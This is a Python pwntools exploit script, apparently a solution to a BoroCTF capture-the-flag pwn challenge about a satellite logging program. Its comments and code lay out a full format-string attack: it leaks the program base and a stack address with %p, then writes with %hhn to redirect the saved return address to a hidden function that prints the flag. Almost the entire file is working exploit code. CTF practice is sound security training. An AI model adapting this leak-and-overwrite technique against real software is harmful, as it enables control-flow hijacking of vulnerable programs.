#!/usr/bin/env python3
# Houston, we have a problem - BoroCTF pwn
# Bug: write_log() does fprintf(file, log) -> format string vuln (output to FITS file,
#      but %n still gives an arbitrary write primitive). No fortify, no %n protection.
# Win: emergency_orbit_realignment() reads ./flag.txt when distance < 160 but is never called.
# Chain: leak PIE base (arg2) + a stack anchor (arg329 = main's saved ebp). Overwrite write_log's
#        saved return address (slot = arg329_value - 0x6c) with emergency() entry, and overwrite
#        the dword that becomes emergency's `distance` arg ([ebp+8] after the ret = slot+8) with a
#        small value (<160). When write_log returns -> emergency(distance<160) -> prints flag.
from pwn import *
import re, sys
context.arch = 'i386'; context.log_level = 'info'
REMOTE = 'remote' in sys.argv
HOST, PORT = 'zlcf0m425j5v.boroctf.com', 31673

def conn():
    return remote(HOST, PORT) if REMOTE else process('/tmp/run/safe_satellite', cwd='/tmp/run')

def write_log(io, p):
    io.recvuntil(b'> '); io.sendline(b'Write log')
    io.recvuntil(b'> '); io.sendline(p)
def write_log_full(io, p):
    write_log(io, p); io.recvuntil(b'Options:', timeout=8)
def print_logs(io):
    io.recvuntil(b'> '); io.sendline(b'Print logs'); return io.recvuntil(b'Options:', timeout=8)

io = conn()

# Phase 1 leak: base from arg2, stack anchor from arg329. Keep fprintf output short (<=80 bytes)
# so the FITS END card survives and Print logs can read the bytes back.
write_log_full(io, b'X%2$p_%329$p')
out = print_logs(io)
leakline = [l for l in out.split(b'\n') if b'0x' in l][0]
hs = re.findall(rb'0x([0-9a-f]{1,8})', leakline)
base           = int(hs[0][:8], 16) - 0x3c4e
anchor         = int(hs[1][:8], 16)      # = main's saved ebp (absolute stack addr)
emergency      = base + 0x3d91
saved_eip_slot = anchor - 0x6c           # = write_log's saved return address slot
dist_slot      = saved_eip_slot + 8
log.info('base=%#x emergency=%#x anchor=%#x saved_eip_slot=%#x',
         base, emergency, anchor, saved_eip_slot)

# Phase 2 write: overwrite saved ret -> emergency, and distance slot -> 1 (<160).
# Manual byte-wise fmtstr: 8 target byte-addresses placed at buffer start (args 6..13),
# directives emitted in ASCENDING target-byte order (so %hhn cumulative count never decreases).
# distance = 0x00000001, emergency = 0x40003d91
byte_targets = []
for i, b in enumerate(p32(1)):           # dist_slot bytes
    byte_targets.append((dist_slot + i, b))
for i, b in enumerate(p32(emergency)):   # saved_eip_slot bytes
    byte_targets.append((saved_eip_slot + i, b))

addrs = b''.join(p32(a) for a, _ in byte_targets)
assert b' ' not in addrs, 'space in addresses'

pad      = b'A'
base_arg = 6
order    = sorted(range(len(byte_targets)), key=lambda k: byte_targets[k][1])
printed  = len(pad) + len(addrs)
cur      = printed
fmt      = b''
for k in order:
    want  = byte_targets[k][1]
    delta = (want - cur) & 0xff
    if delta:
        fmt += b'%' + str(delta).encode() + b'c'
    fmt += b'%' + str(base_arg + k).encode() + b'$hhn'
    cur  += delta
payload = pad + addrs + fmt
assert b' ' not in payload and len(payload) <= 0x4f0, (len(payload), b' ' in payload)
log.info('payload len=%d', len(payload))

io.recvuntil(b'> '); io.sendline(b'Write log')
io.recvuntil(b'> '); io.sendline(payload)
data = io.recvall(timeout=10)
sys.stdout.write(data.decode(errors='replace'))
m = re.search(rb'boroCTF\{[^}]*\}', data)
if m: log.success('FLAG %s', m.group().decode())
else: log.failure('no flag')
